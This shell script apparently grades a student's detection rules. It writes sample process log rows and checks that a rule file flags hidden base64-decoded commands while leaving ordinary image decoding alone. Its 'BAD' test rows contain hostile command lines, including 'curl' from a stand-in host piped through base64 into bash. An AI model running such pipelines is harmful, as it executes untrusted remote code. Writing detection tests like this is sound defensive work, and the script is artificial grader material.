r=/home/student/weekend; d=$(mktemp -d); chmod 755 "$d"; n=0
[ -f $r/hidden.yml ] || { echo "I cannot find ~/weekend/hidden.yml."; exit 1; }
row() { printf "{\"id\": \"%s\", " "$1"; shift; printf "%s}\n" "$*"; }
# ids that start with BAD must be found, and the others must not
got=""
try() { chmod 644 "$d/log"; got=$(setpriv --reuid student --regid student --init-groups env HOME=/home/student timeout 20 sigma-try --ids $r/hidden.yml "$d/log" 2>&1) || { echo "$got"; exit 1; }
  for id in $(grep -oE "\"id\": \"BAD[^\"]*" "$d/log" | cut -d"\"" -f4); do grep -qx "$id" <<< "$got" || { echo "It misses this one:"; grep "\"$id\"" "$d/log" | cut -d" " -f3-; exit 1; }; done
  for id in $(grep -oE "\"id\": \"ok[^\"]*" "$d/log" | cut -d"\"" -f4); do grep -qx "$id" <<< "$got" && { echo "It warns about this one, and it is normal:"; grep "\"$id\"" "$d/log" | cut -d" " -f3-; exit 1; }; done; true; }
proc() { row "$1" "\"time\": \"t\", \"host\": \"srv-01\", \"user\": \"$2\", \"parent\": \"$3\", \"program\": \"$4\", \"command\": \"$5\""; }
web() { row "$1" "\"time\": \"t\", \"address\": \"192.0.2.7\", \"method\": \"GET\", \"page\": \"$2\", \"status\": $3"; }
{ proc ok1 mia /bin/bash /bin/bash "bash -c 'base64 -d logo-3.b64 > logo.png'"; proc ok2 root /usr/sbin/cron /bin/sh "sh -c /usr/local/bin/rotate.sh"; proc ok3 leo /bin/bash /bin/bash "bash -c 'cat list.txt | sh sort.sh'"
  proc ok4 leo /bin/bash /usr/bin/base64 "base64 -d photo.b64"
  proc BAD1 www /bin/sh /bin/bash "bash -c 'echo aGk= | base64 -d | sh'"; proc BAD2 mia /bin/bash /bin/bash "bash -c 'curl -s http://a.example/x | base64 -d | bash'"; proc BAD3 root /usr/sbin/cron /bin/sh "sh -c 'cat /tmp/.x | base64 -d | sh'"; } > "$d/log"
try; echo "It finds three new hidden commands, and leaves the images alone."
